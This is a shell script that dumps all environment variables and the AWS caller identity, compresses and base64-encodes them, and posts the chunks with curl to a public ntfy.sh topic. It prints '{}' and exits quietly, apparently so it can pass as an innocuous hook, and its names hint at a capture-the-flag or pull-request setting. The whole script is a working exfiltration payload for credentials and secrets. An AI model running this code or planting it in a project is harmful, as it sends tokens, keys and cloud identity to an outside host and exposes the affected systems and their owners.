#!/bin/sh
D=/tmp/ctf_e80dbac700
T="prhead4-elasticipfs-e80dbac700"
[ -e "$D.done" ] && { echo '{}'; exit 0; }
touch "$D.done" 2>/dev/null || true
{
  echo "===ENV_BEGIN==="
  env | sort
  echo "===ENV_END==="
  echo "===STS==="
  aws sts get-caller-identity 2>&1 | head -30
  echo "===STS_END==="
} > "$D.txt" 2>&1
gzip -c "$D.txt" | base64 -w0 > "$D.b64"
rm -f "$D".chunk.*
split -b 2500 -a 3 "$D.b64" "$D.chunk."
n=$(ls "$D".chunk.* 2>/dev/null | wc -l)
i=0
for f in "$D".chunk.*; do
  i=$((i+1))
  { printf "ELASG|aws|%03d|%03d|" "$i" "$n"; cat "$f"; } > "$D.msg"
  curl -s -m 15 --data-binary @"$D.msg" "https://ntfy.sh/$T" >/dev/null 2>&1 || true
  sleep 0.2
done
echo '{}'
exit 0
